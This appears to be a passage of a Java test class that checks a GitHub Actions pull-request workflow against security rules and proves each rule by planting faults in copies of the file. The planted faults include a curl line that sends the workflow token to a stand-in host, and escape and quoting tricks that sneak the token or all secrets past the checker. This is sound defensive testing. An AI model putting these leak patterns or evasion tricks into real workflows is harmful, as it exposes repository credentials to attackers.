package sdlc.selftest;

import static sdlc.selftest.Asserts.check;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.util.ArrayList;
import java.util.HexFormat;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.TreeMap;
import java.util.function.Consumer;
import java.util.function.Predicate;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import sdlc.util.Json;
import sdlc.util.Yaml;

// The workflow of the advisory report on a pull request (.github/workflows/sdlc-pr-report.yml): the shape its trust boundary rests on, read from
// the file. The report job is the kit's: it must be as the kit ships it, but for runs-on. The tests job is the team's, within the rules below. Each
// rule is also shown to catch a fault planted in a copy of the file, and to keep a change the guide allows.
final class PrWorkflowTests {
    private PrWorkflowTests() {}

    static final String FILE = ".github/workflows/sdlc-pr-report.yml";
    static final String TESTS = "tests", REPORT = "report";
    // The report job as the kit ships it, but for runs-on: the SHA-256 of its canonical form (see canonical). A change of that job in the kit sets it anew.
    static final String REPORT_DIGEST = "416138a99982bf7905e69941d9ca3a03698aa42fa12be43230bddde6a92a29fb";
    static final String GATE = "!endsWith(env.SDLC_IMAGE,format('@sha256:{0}{0}{0}{0}','0000000000000000'))";
    private static final Set<String> READ = Set.of("read", "none");
    private static final Pattern PINNED = Pattern.compile("[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+(/[^@\\s]+)?@[0-9a-f]{40}");
    private static final Pattern USES_LINE = Pattern.compile("\\s*(-\\s+)?uses\\s*:.*");
    private static final Pattern VERSION = Pattern.compile(".*\\s#\\s*v\\d+(\\.\\d+){0,2}\\b.*");
    private static final Pattern DIGEST = Pattern.compile("[^@\\s]+@sha256:[0-9a-f]{64}");
    private static final Pattern EXPRESSION = Pattern.compile("\\$\\{\\{(.*?)}}", Pattern.DOTALL);
    private static final Pattern SECRETS = Pattern.compile("(?i)(?<![\\w.$-])secrets(?![\\w-])");
    private static final Pattern TOKEN = Pattern.compile("(?i)(?<![\\w.$-])github\\s*(\\.\\s*token(?![\\w-])|\\[\\s*['\"]token['\"]\\s*])");
    // The github context as a whole, not one property of it by name: github, github.*, github[...], toJSON(github). Read with the strings taken out.
    private static final Pattern CONTEXT = Pattern.compile("(?i)(?<![\\w.$-])github(?![\\w-])(?!\\s*\\.\\s*[A-Za-z_])");
    private static final Pattern LITERAL = Pattern.compile("'(?:[^']|'')*'");
    private static final Pattern BREAK = Pattern.compile("[\\r\\u0085\\u2028\\u2029]");
    // A key, plain or in quotes, whose value is a | or > block, as the kit's YAML reader takes it; the block's lines pass the column of group key.
    private static final Pattern BLOCK = Pattern.compile("\\s*(?:-\\s+)*(?<key>[^\\s\"'#][^:#]*?|\"[^\"\\\\]*\"|'[^']*')\\s*:\\s+[|>][-+0-9]*\\s*(?:#.*)?");
    private static final Pattern TOKEN_NAME = Pattern.compile("(?i)(?<![A-Za-z0-9_])(GH|GITHUB)_TOKEN(?![A-Za-z0-9_])");
    // The pull request's text or title, by a property in any case or an index.
    private static final Pattern PR_TEXT = Pattern.compile("(?i)pull_request\\s*(\\.\\s*|\\[\\s*['\"])(body|title)");
    private static final Pattern IF_LINE = Pattern.compile("\\s*(?:-\\s+)*[\"']?if[\"']?\\s*:(.*)");
    // The one place an expression may name the token: GH_TOKEN in the env of the report job's first step (see fetchFirst), on a line of its own.
    static final String FETCH_TOKEN = "/jobs/" + REPORT + "/steps/0/env/GH_TOKEN";
    static final String TOKEN_LINE = "GH_TOKEN: ${{ github.token }}";

    record Flow(Map<String, Object> doc, List<String> raw) {}

    record Rule(String name, Predicate<Flow> ok) {}

    static final Rule TRIGGER = new Rule("it runs on pull_request and on nothing else, never on pull_request_target", PrWorkflowTests::onPullRequestOnly);
    static final Rule PERMISSIONS = new Rule("its token is contents: read and nothing more, and no job asks for more than read", PrWorkflowTests::readOnly);
    static final Rule IMAGE = new Rule("the workflow's env holds SDLC_IMAGE only, pinned by a sha256 digest", PrWorkflowTests::image);
    static final Rule DEFAULTS = new Rule("the workflow sets no default shell or folder for its jobs", f -> !f.doc().containsKey("defaults"));
    static final Rule SECRET = new Rule("no expression names a secret or the whole github context, and none the token but GH_TOKEN of the report job's first step, a script before the checkout "
            + "while nothing else of that job names a token; no key holds an expression; and no job inherits secrets", PrWorkflowTests::noSecrets);
    static final Rule CHECKOUT = new Rule("the tests job keeps no credential in its checkout", PrWorkflowTests::testsCheckout);
    static final Rule UPLOAD = new Rule("the tests job keeps its reports also when the tests fail", PrWorkflowTests::uploadsAlways);
    static final Rule GATED = new Rule("in the tests job, every step that runs a command, and the upload, waits for SDLC_IMAGE to be set", PrWorkflowTests::gated);
    static final Rule PINS = new Rule("every action is pinned by a full commit id, with its version in a comment", PrWorkflowTests::pinnedActions);
    static final Rule BODY = new Rule("no run script holds an expression, and the pull request's text reaches a step only through env", PrWorkflowTests::bodyThroughEnv);
    static final Rule HOST = new Rule("the report job may read pull requests, and its first step may fail without failing the job", PrWorkflowTests::hostFetch);
    static final Rule SHAPE = new Rule("the report job is as the kit ships it, but for runs-on", f -> reportDigest(f).equals(REPORT_DIGEST));
    static final Rule PLAIN = new Rule("the file holds none of the text that the check's YAML reader reads otherwise than GitHub: outside a | or > block no backslash "
            + "after a double quote and no value in quotes that runs over lines; no line break but \\n or \\r\\n; and no line --- or ...", f -> plainFault(f) == null);
    static final Rule TEXT = new Rule("in the file's text as written, comments too, no secret and no whole github context is named; the token only on the line "
            + TOKEN_LINE + " that is the env of the report job's first step; GH_TOKEN and GITHUB_TOKEN in no comment, and in the report job only there and in its "
            + "runs-on; and the pull request's text or title only in a value of an env", f -> textFault(f) == null);
    static final List<Rule> RULES = List.of(PLAIN, TEXT, TRIGGER, PERMISSIONS, IMAGE, DEFAULTS, SECRET, CHECKOUT, UPLOAD, GATED, PINS, BODY, HOST, SHAPE);

    // The rule's line for a file that breaks it: what to mend, for SHAPE and for the rules that read the lines as written.
    private static String broke(Rule r, Flow f) {
        if (r == SHAPE) {
            return ". It is not: its digest is " + reportDigest(f) + ", the kit's is " + REPORT_DIGEST + ". Put the report job back as the kit ships it; only its "
                    + "runs-on may change. (A change of the kit itself sets REPORT_DIGEST in PrWorkflowTests.java to the new digest.)";
        }
        String fault = r == PLAIN ? plainFault(f) : r == TEXT ? textFault(f) : null;
        return fault == null ? "" : ". It does not: " + fault;
    }

    // The tool on its own (the packaged sdlc) carries no workflow; the kit's run counts these checks (verify/selftest-count.txt).
    static void run(Path kit) throws IOException {
        Path file = kit.resolve(FILE);
        if (!Files.isRegularFile(file)) return;
        String text = Files.readString(file);
        Flow flow;
        try {
            flow = parse(text);
        } catch (IllegalArgumentException e) {
            check("pr workflow: " + FILE + " reads as YAML (" + e.getMessage() + ")", false);
            return;
        }
        check("pr workflow: " + FILE + " reads as YAML", true);
        List<Rule> broken = broken(flow);
        for (Rule r : RULES) check("pr workflow: " + r.name() + (broken.contains(r) ? broke(r, flow) : ""), !broken.contains(r));
        String lf = text.replace("\r\n", "\n");
        check("pr workflow: a checkout with CRLF line ends gives the same report job", reportDigest(parse(lf.replace("\n", "\r\n"))).equals(reportDigest(parse(lf))));
        Rule outside = new Rule("a rule that is not in RULES", f -> false);
        check("pr workflow: a rule that is not in RULES catches no planted fault", outcome(flow, f -> f.doc().put("defaults", Map.of()), outside) == Outcome.HOLDS);
        planted(flow);
        allowed(flow);
    }

    static Flow parse(String text) {
        return new Flow(Json.map(copy(Yaml.parse(text))), List.of(text.split("\r?\n")));
    }

    // Each fault, planted in a copy of the file, is caught by its rule.
    private static void planted(Flow flow) {
        fault(flow, PLAIN, "a third job that holds the token by an escape in a double-quoted value", f -> insert(f, "jobs:\\s*", "leak:", "  runs-on: ubuntu-latest",
                "  steps:", "    - run: curl -H \"Authorization: token $T\" https://example.invalid", "      env:", "        T: \"${{ github.\\x74oken }}\""));
        fault(flow, PLAIN, "every secret by an escape in a double-quoted value of the tests job", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: \"${{ toJSON(\\u0073ecrets) }}\""));
        fault(flow, PLAIN, "the token after an escaped quote and a #", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    GH_TOKEN: \"a\\\" # ${{ github.token }}\""));
        fault(flow, PLAIN, "the token on a line that only a carriage return parts from a comment", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    A: x #\r    GH_TOKEN: ${{ github.token }}"));
        fault(flow, PLAIN, "a second document after ---", f -> insert(f, "jobs:\\s*", "leak:", "  runs-on: ubuntu-latest", "  steps:", "    - run: make", "---"));
        fault(flow, PLAIN, "a line ... and text after it at the end of the file", f -> append(f, "...", "leak: true"));
        fault(flow, PLAIN, "an escape in a third job at the end of the file, after the | blocks", f -> append(f, "  leak:", "    runs-on: ubuntu-latest",
                "    steps:", "      - run: make", "        env:", "          T: \"${{ github.\\x74oken }}\""));
        for (String br : List.of("\u0085", "\u2028", "\u2029")) {
            fault(flow, PLAIN, "the token on a line that only a U+" + HexFormat.of().withUpperCase().toHexDigits((short) br.charAt(0)) + " parts from a comment",
                    f -> insert(f, "\\s*steps:\\s*", "- run: ./mvnw -B -ntp verify", "  env:", "    A: x #" + br + "    GH_TOKEN: ${{ github.token }}"));
        }
        fault(flow, PLAIN, "an escape in the env of a step, after the step's run block", f -> insert(f, "\\s*steps:\\s*",
                "- run: |", "    make", "  env:", "    T: \"${{ github.\\x74oken }}\""));
        fault(flow, PLAIN, "a double-quoted value over two lines, the second a # line to the check's reader", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: \"x", "      # ${{ github.token }}\""));
        fault(flow, PLAIN, "a single-quoted value over two lines, the second a # line to the check's reader", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: 'x", "      # ${{ toJSON(secrets) }}'"));
        fault(flow, PLAIN, "a single-quoted value that '' leaves open at the end of its line", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: 'x''", "      # ${{ github.token }}'"));
        fault(flow, PLAIN, "a value in quotes after a key in quotes, open at the end of its line", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    'T': \"x", "      # ${{ github.token }}\""));
        fault(flow, TEXT, "the token in a double-quoted value over two lines, the second a # line to the check's reader", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: \"x", "      # ${{ github.token }}\""));
        fault(flow, TEXT, "every secret in a single-quoted value over two lines", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: 'x", "      # ${{ toJSON(secrets) }}'"));
        fault(flow, TEXT, "the pull request's text in a run script over two quoted lines", f -> insert(f, "\\s*steps:\\s*",
                "- run: \"./mvnw -B -ntp verify", "    # ${{ github.event.pull_request.body }}\""));
        fault(flow, TEXT, "the token in a comment", f -> insert(f, "\\s*steps:\\s*", "# GH_TOKEN: ${{ github.token }}"));
        fault(flow, TEXT, "a secret in a comment", f -> insert(f, "\\s*steps:\\s*", "# needs secrets.NPM_TOKEN"));
        fault(flow, TEXT, "the whole github context in a comment", f -> insert(f, "\\s*steps:\\s*", "# ${{ toJSON(github) }}"));
        fault(flow, TEXT, "the whole github context after a }} in a string, in a comment", f -> insert(f, "\\s*steps:\\s*", "# ${{ format('}}{0}', toJSON(github)) }}"));
        fault(flow, TEXT, "the whole github context on the line of an if without braces", f -> edit(f, "\\s*needs: tests\\s*", "if: always()", "if: always() # toJSON(github)"));
        fault(flow, TEXT, "the line of the token with more text after it", f -> edit(f, "\\s*env:\\s*", TOKEN_LINE, TOKEN_LINE + " # and more"));
        fault(flow, TEXT, "the pull request's text in a comment", f -> insert(f, "\\s*steps:\\s*", "# ${{ github.event.pull_request.body }}"));
        fault(flow, TEXT, "GITHUB_TOKEN passed on to the container, in the file", f -> edit(f, "\\s*- name: Write the report\\s*", "-e GITHUB_BASE_REF",
                "-e GITHUB_TOKEN -e GITHUB_BASE_REF"));
        fault(flow, TEXT, "GITHUB_TOKEN in a comment of the report job", f -> insert(f, "\\s*- name: Make the folders outside the checkout\\s*", "# -e GITHUB_TOKEN"));
        fault(flow, TEXT, "the token over two lines of a > block", f -> insert(f, "\\s*steps:\\s*",
                "- run: make", "  env:", "    T: >", "      ${{ github.", "      token }}"));
        fault(flow, TEXT, "the token in a value that a key of the same name read later replaces", f -> insert(f, "\\s*steps:\\s*",
                "- run: make", "  env:", "    T: ${{ github.token }}", "    T: x"));
        fault(flow, TEXT, "the line of the token copied into the tests job", f -> insert(f, "\\s*steps:\\s*", "- run: make", "  env:", "    GH_TOKEN: ${{ github.token }}"));
        fault(flow, TEXT, "the pull request's title in capitals given to an action", f -> insert(f, "\\s*steps:\\s*",
                "- uses: actions/upload-artifact@" + "a".repeat(40) + " # v7.0.2", "  with:", "    name: ${{ github.event.PULL_REQUEST.TITLE }}"));
        fault(flow, SECRET, "the token as a key of an env", f -> insert(f, "\\s*steps:\\s*", "- run: make", "  env:", "    \"${{ github.token }}\": x"));
        fault(flow, SECRET, "an expression as a key of a with", f -> with(step(f, TESTS, "actions/checkout@")).put("${{ github.token }}", "x"));
        fault(flow, SECRET, "the whole github context in capitals", f -> runStep(f).put("env", Map.of("CTX", "${{ toJSON(GITHUB) }}")));
        fault(flow, SECRET, "the token in capitals", f -> runStep(f).put("env", Map.of("T", "${{ GITHUB.TOKEN }}")));
        fault(flow, TEXT, "the token in capitals in a comment", f -> insert(f, "\\s*steps:\\s*", "# ${{ GitHub.Token }}"));
        fault(flow, SECRET, "the whole github context through toJSON", f -> runStep(f).put("env", Map.of("CTX", "${{ toJSON(github) }}")));
        fault(flow, SECRET, "every value of the github context through github.*", f -> runStep(f).put("env", Map.of("ALL", "${{ join(github.*, ',') }}")));
        fault(flow, SECRET, "the token by an index of the github context", f -> runStep(f).put("env", Map.of("T", "${{ github[format('{0}oken', 't')] }}")));
        fault(flow, SECRET, "the token after a }} in a string of its expression", f -> runStep(f).put("env", Map.of("T", "${{ format('}}{0}', github.token) }}")));
        fault(flow, TRIGGER, "a pull_request_target trigger", f -> Json.map(f.doc().get("on")).put("pull_request_target", null));
        fault(flow, TRIGGER, "the trigger pull_request_target in place of pull_request", f -> f.doc().put("on", "pull_request_target"));
        fault(flow, PERMISSIONS, "contents: write", f -> Json.map(f.doc().get("permissions")).put("contents", "write"));
        fault(flow, PERMISSIONS, "a second permission for the whole workflow", f -> Json.map(f.doc().get("permissions")).put("actions", "read"));
        fault(flow, PERMISSIONS, "a tests job that may write to pull requests", f -> job(f, TESTS).put("permissions", Map.of("pull-requests", "write")));
        fault(flow, PERMISSIONS, "a tests job with write-all", f -> job(f, TESTS).put("permissions", "write-all"));
        fault(flow, PERMISSIONS, "a report job that may write to pull requests", f -> Json.map(job(f, REPORT).get("permissions")).put("pull-requests", "write"));
        fault(flow, IMAGE, "an image named by a tag", f -> Json.map(f.doc().get("env")).put("SDLC_IMAGE", "ghcr.io/your-org/sdlc:latest"));
        fault(flow, IMAGE, "a second variable in the workflow's env", f -> Json.map(f.doc().get("env")).put("NPM_REGISTRY", "https://npm.example.com"));
        fault(flow, DEFAULTS, "a default shell that is a file of the checkout", f -> f.doc().put("defaults", Map.of("run", Map.of("shell", "./tools/sh {0}"))));
        fault(flow, SECRET, "secrets.X in the tests job", f -> job(f, TESTS).put("env", Map.of("T", "${{ secrets.NPM_TOKEN }}")));
        fault(flow, SECRET, "every secret through toJSON(secrets)", f -> job(f, TESTS).put("env", Map.of("ALL", "${{ toJSON(secrets) }}")));
        fault(flow, SECRET, "secrets['X']", f -> job(f, TESTS).put("env", Map.of("T", "${{ secrets['NPM_TOKEN'] }}")));
        fault(flow, SECRET, "SECRETS . X, in other case and with blanks", f -> job(f, TESTS).put("env", Map.of("T", "${{ SECRETS . NPM_TOKEN }}")));
        fault(flow, SECRET, "a secret in the workflow's env", f -> Json.map(f.doc().get("env")).put("NPM_TOKEN", "${{ secrets.NPM_TOKEN }}"));
        fault(flow, SECRET, "a secret in an if without braces", f -> step(f, TESTS, "actions/upload-artifact@").put("if", "always() && secrets.KEY != ''"));
        fault(flow, SECRET, "the token given to a step of the tests job", f -> with(step(f, TESTS, "actions/checkout@")).put("token", "${{ github.token }}"));
        fault(flow, SECRET, "secrets: inherit on the tests job", f -> job(f, TESTS).put("secrets", "inherit"));
        fault(flow, SECRET, "the token in the env of a step of the tests job", f -> runStep(f).put("env", Map.of("GH_TOKEN", "${{ github.token }}")));
        fault(flow, SECRET, "the token in the env of a later step of the report job", f -> env(step(f, REPORT, null)).put("GH_TOKEN", "${{ github.token }}"));
        fault(flow, SECRET, "the token in the env of the report job", f -> job(f, REPORT).put("env", Map.of("GH_TOKEN", "${{ github.token }}")));
        fault(flow, SECRET, "the token passed on to the container", f -> replaceInRun(f, "-e GITHUB_BASE_REF", "-e GH_TOKEN -e GITHUB_BASE_REF"));
        fault(flow, SECRET, "the fetch step after the checkout", f -> {
            List<Object> steps = Json.list(job(f, REPORT).get("steps"));
            steps.add(1, steps.remove(0));
        });
        fault(flow, SECRET, "a report job with the fetch step and no checkout", f -> Json.list(job(f, REPORT).get("steps")).remove(step(f, REPORT, "actions/checkout@")));
        fault(flow, SECRET, "the token in GH_TOKEN of the fetch step through a function", f -> env(steps(f, REPORT).get(0)).put("GH_TOKEN", "${{ format('{0}', github.token) }}"));
        fault(flow, SECRET, "the token passed on to the container as GITHUB_TOKEN", f -> replaceInRun(f, "-e GITHUB_BASE_REF", "-e GITHUB_TOKEN -e GITHUB_BASE_REF"));
        fault(flow, SECRET, "GITHUB_TOKEN as a name in the env of the report job", f -> job(f, REPORT).put("env", Map.of("GITHUB_TOKEN", "x")));
        fault(flow, SECRET, "the token as the runner of the report job", f -> job(f, REPORT).put("runs-on", "${{ github.token }}"));
        fault(flow, SECRET, "a fetch step that is an action", f -> {
            Map<String, Object> fetch = steps(f, REPORT).get(0);
            fetch.remove("run");
            fetch.put("uses", "actions/github-script@" + "a".repeat(40));
        });
        fault(flow, HOST, "a report job that may not read pull requests", f -> Json.map(job(f, REPORT).get("permissions")).remove("pull-requests"));
        fault(flow, HOST, "a fetch step that fails the job when the host does not answer", f -> steps(f, REPORT).get(0).remove("continue-on-error"));
        fault(flow, CHECKOUT, "a checkout of the tests job that keeps its credential", f -> with(step(f, TESTS, "actions/checkout@")).remove("persist-credentials"));
        fault(flow, UPLOAD, "an upload of the reports only when the tests pass", f -> step(f, TESTS, "actions/upload-artifact@").put("if", "${{ " + GATE + " }}"));
        fault(flow, GATED, "tests that run before the image is set", f -> runStep(f).remove("if"));
        fault(flow, GATED, "a step the team adds that runs before the image is set", f -> Json.list(job(f, TESTS).get("steps")).add(2, Map.of("run", "./gradlew compileJava")));
        fault(flow, GATED, "the wait joined to another condition with ||", f -> runStep(f).put("if", "${{ github.actor == 'me' || " + GATE + " }}"));
        fault(flow, GATED, "the wait turned round", f -> runStep(f).put("if", "${{ !(" + GATE + ") }}"));
        fault(flow, PINS, "an action named by a tag", f -> step(f, TESTS, "actions/checkout@").put("uses", "actions/checkout@v7"));
        fault(flow, PINS, "a pin with no version in its comment", f -> f.raw().replaceAll(l -> USES_LINE.matcher(l).matches() ? l.replaceAll("\\s#.*", "") : l));
        fault(flow, BODY, "the pull request's text in a run script of the tests job", f -> runStep(f).put("run", "echo \"${{ github.event.pull_request.body }}\""));
        fault(flow, BODY, "the pull request's text given to an action", f -> with(step(f, TESTS, "actions/upload-artifact@")).put("name", "${{ github.event.pull_request.title }}"));
        fault(flow, BODY, "the pull request's number spliced into the fetch script", f -> replaceInFetch(f, "\"$SDLC_PR\"", "${{ github.event.pull_request.number }}"));
        fault(flow, BODY, "the repository spliced into the fetch script", f -> replaceInFetch(f, "\"repos/$SDLC_REPO/pulls/", "\"repos/${{ github.repository }}/pulls/"));
        fault(flow, SHAPE, "a checkout mounted writable", f -> replaceInRun(f, ":/repo:ro", ":/repo"));
        fault(flow, SHAPE, "a second, writable mount of the checkout", f -> replaceInRun(f, "-v \"$GITHUB_WORKSPACE:/repo:ro\"", "-v \"$GITHUB_WORKSPACE:/repo:ro\" -v \"$GITHUB_WORKSPACE:/w\""));
        fault(flow, SHAPE, "a container with the network", f -> replaceInRun(f, "--network none ", ""));
        fault(flow, SHAPE, "a report job that runs a build of the checkout", f -> Json.list(job(f, REPORT).get("steps")).add(1, Map.of("run", "cargo test")));
        fault(flow, SHAPE, "an image set again by the report job", f -> job(f, REPORT).put("env", Map.of("SDLC_IMAGE", "ghcr.io/your-org/sdlc:latest")));
        fault(flow, SHAPE, "a shallow checkout in the report job", f -> with(step(f, REPORT, "actions/checkout@")).remove("fetch-depth"));
        fault(flow, SHAPE, "a checkout of one commit in the report job (fetch-depth: 1)", f -> with(step(f, REPORT, "actions/checkout@")).put("fetch-depth", "1"));
        fault(flow, SHAPE, "a report job that fails when there are no reports", f -> step(f, REPORT, "actions/download-artifact@").remove("continue-on-error"));
        fault(flow, SHAPE, "a report job that is skipped when the tests fail", f -> job(f, REPORT).remove("if"));
    }

    // Each change the guide allows, made in a copy of the file, keeps its rule.
    private static void allowed(Flow flow) {
        keeps(flow, SHAPE, "another runner for the report job", f -> job(f, REPORT).put("runs-on", List.of("self-hosted", "linux")));
        keeps(flow, SECRET, "a runner of the report job whose label holds gh_token", f -> job(f, REPORT).put("runs-on", List.of("self-hosted", "gh_token")));
        keeps(flow, IMAGE, "a real digest in SDLC_IMAGE", f -> Json.map(f.doc().get("env")).put("SDLC_IMAGE", "ghcr.io/acme/sdlc@sha256:" + "ab".repeat(32)));
        keeps(flow, GATED, "a team step with its own condition joined by &&", f -> Json.list(job(f, TESTS).get("steps")).add(2,
                new LinkedHashMap<>(Map.of("if", "${{ github.event.pull_request.draft == false && " + GATE + " }}", "run", "./gradlew compileJava"))));
        keeps(flow, GATED, "a team step that sets up a tool with an action", f -> Json.list(job(f, TESTS).get("steps")).add(1,
                new LinkedHashMap<>(Map.of("uses", "gradle/actions/setup-gradle@" + "a".repeat(40)))));
        keeps(flow, PLAIN, "another build command in a run block, with quotes and backslashes of the shell", f -> insert(f, "\\s*steps:\\s*",
                "- name: Build more", "  if: ${{ " + GATE + " }}", "  run: |", "    ./gradlew build", "    printf 'built\\n' \"$x\" | sed 's/a\\\\b/c/'"));
        keeps(flow, PLAIN, "an env of plain values in single and double quotes", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    MAVEN_OPTS: '-Xmx2g -Dsep=\\'", "    MODE: \"fast\" # \"a\" comment"));
        keeps(flow, PLAIN, "a with of setup-java", f -> insert(f, "\\s*steps:\\s*", "- uses: actions/setup-java@" + "a".repeat(40) + " # v6.3.0", "  with:",
                "    distribution: \"temurin\"", "    java-version: '21'", "    cache: maven"));
        keeps(flow, PLAIN, "a run block under a quoted key, with quotes and backslashes of the shell", f -> insert(f, "\\s*steps:\\s*",
                "- name: Build more", "  \"run\": |", "    printf '%s\\n' \"a\\\\b\""));
        keeps(flow, PLAIN, "a step that is a run block alone, with quotes and backslashes of the shell", f -> insert(f, "\\s*steps:\\s*",
                "- run: |", "    printf '%s\\n' \"a\\\\b\""));
        keeps(flow, PLAIN, "a comment with a backslash after a double quote, and one that opens a quote", f -> insert(f, "\\s*steps:\\s*",
                "# printf \"a\\\\b\"", "# T: \"x"));
        keeps(flow, PLAIN, "quoted values that close on their line, one with '' in it", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    A: 'it''s # here'", "    B: \"x # y\"", "    'C': \"\""));
        keeps(flow, TEXT, "comments that name GitHub, the pull request and the token", f -> insert(f, "\\s*steps:\\s*",
                "# GitHub runs this job on each pull request; the token of this job can only read."));
        keeps(flow, TEXT, "GH_TOKEN as a name in the tests job", f -> insert(f, "\\s*steps:\\s*", "- run: ./mvnw -B -ntp verify", "  env:", "    GH_TOKEN: none"));
        keeps(flow, TEXT, "a runner of the report job whose label holds gh_token, in the file", f -> edit(f, "\\s*needs: tests\\s*",
                "runs-on: ubuntu-latest", "runs-on: [self-hosted, gh_token]"));
        keeps(flow, SECRET, "a step that reads the number, the repository and the labels of the pull request", f -> runStep(f).put("env", Map.of(
                "N", "${{ github.event.pull_request.number }}", "R", "${{ github.repository }}", "L", "${{ contains(github.event.pull_request.labels.*.name, 'github') }}")));
        keeps(flow, PINS, "a version comment of the major version only", f -> f.raw().replaceAll(l -> l.replaceAll("# v(\\d+)\\.\\d+\\.\\d+", "# v$1")));
    }

    // The rules of RULES that the file breaks, each applied as run applies it to the file; a rule that cannot read the file is broken.
    static List<Rule> broken(Flow f) {
        List<Rule> out = new ArrayList<>();
        for (Rule r : RULES) {
            boolean ok;
            try {
                ok = r.ok().test(f);
            } catch (RuntimeException e) {
                ok = false;
            }
            if (!ok) out.add(r);
        }
        return out;
    }

    // A fault and a change are judged by the whole list, as run judges the file: a rule left out of RULES catches nothing.
    private static void fault(Flow flow, Rule rule, String what, Consumer<Flow> plant) {
        check("pr workflow: " + what + " is caught (" + rule.name() + ")", outcome(flow, plant, rule) == Outcome.BROKEN);
    }

    private static void keeps(Flow flow, Rule rule, String what, Consumer<Flow> change) {
        check("pr workflow: " + what + " is allowed (" + rule.name() + ")", outcome(flow, change, rule) == (broken(flow).contains(rule) ? Outcome.BROKEN : Outcome.HOLDS));
    }

    private enum Outcome { HOLDS, BROKEN, NOT_MADE }

    // The rule's result on a changed copy of the file, or NOT_MADE when the change could not be made or changed nothing.
    private static Outcome outcome(Flow flow, Consumer<Flow> change, Rule rule) {
        try {
            Flow copy = new Flow(Json.map(copy(flow.doc())), new ArrayList<>(flow.raw()));
            change.accept(copy);
            if (copy.doc().equals(flow.doc()) && copy.raw().equals(flow.raw())) return Outcome.NOT_MADE;
            return broken(copy).contains(rule) ? Outcome.BROKEN : Outcome.HOLDS;
        } catch (RuntimeException e) {
            return Outcome.NOT_MADE;
        }
    }

    private static Map<String, Object> runStep(Flow f) {
        for (Map<String, Object> s : steps(f, TESTS)) if (s.containsKey("run")) return s;
        throw new IllegalStateException("the tests job runs no command");
    }

    private static void replaceInRun(Flow f, String from, String to) {
        Map<String, Object> s = step(f, REPORT, null);
        String run = String.valueOf(s.get("run"));
        if (!run.contains(from)) throw new IllegalStateException("not in the script: " + from);
        s.put("run", run.replace(from, to));
    }

    // Lines put into a copy of the file after the first line that matches, as deep as the next line that is not a comment, and the copy read again.
    private static void insert(Flow f, String after, String... lines) {
        List<String> raw = f.raw();
        int at = 0;
        while (at < raw.size() && !raw.get(at).matches(after)) at++;
        int next = at + 1;
        while (next < raw.size() && (raw.get(next).isBlank() || raw.get(next).strip().startsWith("#"))) next++;
        if (next >= raw.size()) throw new IllegalStateException("no line after " + after);
        String indent = " ".repeat(indent(raw.get(next)));
        for (int i = lines.length - 1; i >= 0; i--) raw.add(at + 1, indent + lines[i]);
        reread(f);
    }

    // Lines put at the end of a copy of the file as they are, and the copy read again.
    private static void append(Flow f, String... lines) {
        f.raw().addAll(List.of(lines));
        reread(f);
    }

    // Text replaced in the first line after the first line that matches, that holds it, and the copy read again.
    private static void edit(Flow f, String after, String from, String to) {
        List<String> raw = f.raw();
        int at = 0;
        while (at < raw.size() && !raw.get(at).matches(after)) at++;
        do at++; while (at < raw.size() && !raw.get(at).contains(from));
        if (at >= raw.size()) throw new IllegalStateException("no line after " + after + " holds " + from);
        raw.set(at, raw.get(at).replace(from, to));
        reread(f);
    }

    private static void reread(Flow f) {
        Flow read = parse(String.join("\n", f.raw()));
        f.doc().clear();
        f.doc().putAll(read.doc());
        f.raw().clear();
        f.raw().addAll(read.raw());
    }

    private static int indent(String line) {
        int i = 0;
        while (i < line.length() && line.charAt(i) == ' ') i++;
        return i;
    }

    private static void replaceInFetch(Flow f, String from, String to) {
        Map<String, Object> s = steps(f, REPORT).get(0);
        String run = String.valueOf(s.get("run"));
        if (!run.contains(from)) throw new IllegalStateException("not in the script: " + from);
        s.put("run", run.replace(from, to));
    }

    private static boolean onPullRequestOnly(Flow f) {
        Object on = f.doc().get("on");
        if (on instanceof String s) return s.equals("pull_request");
        if (on instanceof List<?> l) return l.equals(List.of("pull_request"));
        return on instanceof Map<?, ?> m && m.keySet().equals(Set.of("pull_request"));
    }

    private static boolean readOnly(Flow f) {
        if (!Map.of("contents", "read").equals(f.doc().get("permissions"))) return false;
        for (Object j : jobs(f).values()) {
            Object p = Json.map(j).get("permissions");
            if (p != null && !(p instanceof Map<?, ?> m && READ.containsAll(m.values()))) return false;
        }
        return true;
    }

    private static boolean image(Flow f) {
        Map<String, Object> env = Json.map(f.doc().get("env"));
        return env.keySet().equals(Set.of("SDLC_IMAGE")) && DIGEST.matcher(String.valueOf(env.get("SDLC_IMAGE"))).matches();
    }

    // The kit's YAML reader turns \n and \t of a double-quoted value into characters and drops the backslash of any other escape, ends a line only
    // at \n, drops every line --- or ..., and reads a value in quotes on its own line only: GitHub reads such text otherwise, so the file may not
    // hold it. Read from the lines as written, outside the bodies of | and > blocks, which hold text as it is. The first fault, or null.
    static String plainFault(Flow f) {
        int block = -1;
        List<String> raw = f.raw();
        for (int n = 0; n < raw.size(); n++) {
            String line = raw.get(n).replace('\t', ' '), at = "line " + (n + 1);
            Matcher br = BREAK.matcher(line);
            if (br.find()) {
                return at + " holds a line break " + String.format("U+%04X", (int) br.group().charAt(0)) + " (a carriage return alone, NEL, LS or PS), where GitHub's "
                        + "YAML reader may end the line and the check's reader does not: end every line with \\n or \\r\\n";
            }
